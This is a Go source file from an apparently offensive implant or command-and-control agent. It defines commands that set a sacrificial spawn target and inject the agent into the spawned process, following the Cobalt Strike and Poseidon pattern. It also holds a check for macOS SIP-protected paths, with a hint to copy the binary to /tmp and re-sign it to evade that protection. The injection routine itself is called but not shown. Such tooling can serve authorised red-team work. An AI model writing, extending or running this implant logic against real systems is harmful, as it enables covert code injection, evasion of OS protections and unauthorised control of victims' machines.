package implant

import (
	"fmt"
	"os"
	"runtime"
	"strings"
	"time"
)

// rspawnState tracks the spawned sacrificial process.
type rspawnState struct {
	cmdline []string
	pid     int
	started time.Time
	proc    *os.Process
	exited  bool
}

// rspawnto: show or set the spawn target (CS/Poseidon pattern).
//   rspawnto                 → show current setting
//   rspawnto /bin/sleep 9000 → set spawn target
func rspawnToCommand(a *agent, args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawnto: agent state unavailable")
	}
	if len(args) == 0 {
		a.mu.Lock()
		defer a.mu.Unlock()
		if len(a.rspawnTo) == 0 {
			return "rspawnto: not set", nil
		}
		return "rspawnto: " + strings.Join(a.rspawnTo, " "), nil
	}

	path := args[0]
	if _, err := os.Stat(path); err != nil {
		return "", fmt.Errorf("rspawnto: %s: %w", path, err)
	}

	cmdline := append([]string(nil), args...)
	a.mu.Lock()
	a.rspawnTo = cmdline
	a.mu.Unlock()
	return "", nil // quiet on success; errors only
}

// rspawn: spawn the configured target and inject the agent into it.
func rspawnCommand(a *agent, args []string) (string, error) {
	if a == nil {
		return "", fmt.Errorf("rspawn: agent state unavailable")
	}
	a.mu.Lock()
	cmdline := append([]string(nil), a.rspawnTo...)
	existing := a.rspawn != nil && !a.rspawn.exited
	a.mu.Unlock()

	if len(cmdline) == 0 {
		return "", fmt.Errorf("rspawn: no spawn target; use: rspawnto <path> [args...]")
	}
	if existing {
		return "", fmt.Errorf("rspawn: already running (use 'kill' to stop first)")
	}
	if _, err := os.Stat(cmdline[0]); err != nil {
		return "", fmt.Errorf("rspawn: target not found: %w", err)
	}
	if runtime.GOOS == "darwin" && isProtectedPath(cmdline[0]) {
		return "", fmt.Errorf("rspawn: %s is SIP-protected; copy to /tmp and re-sign", cmdline[0])
	}

	// inject (platform-specific; the injection code spawns the process)
	return rspawnInjectReal(a)
}

func isProtectedPath(path string) bool {
	for _, base := range []string{"/bin/", "/sbin/", "/usr/bin/", "/usr/sbin/", "/System/"} {
		if strings.HasPrefix(path, base) {
			return true
		}
	}
	return false
}
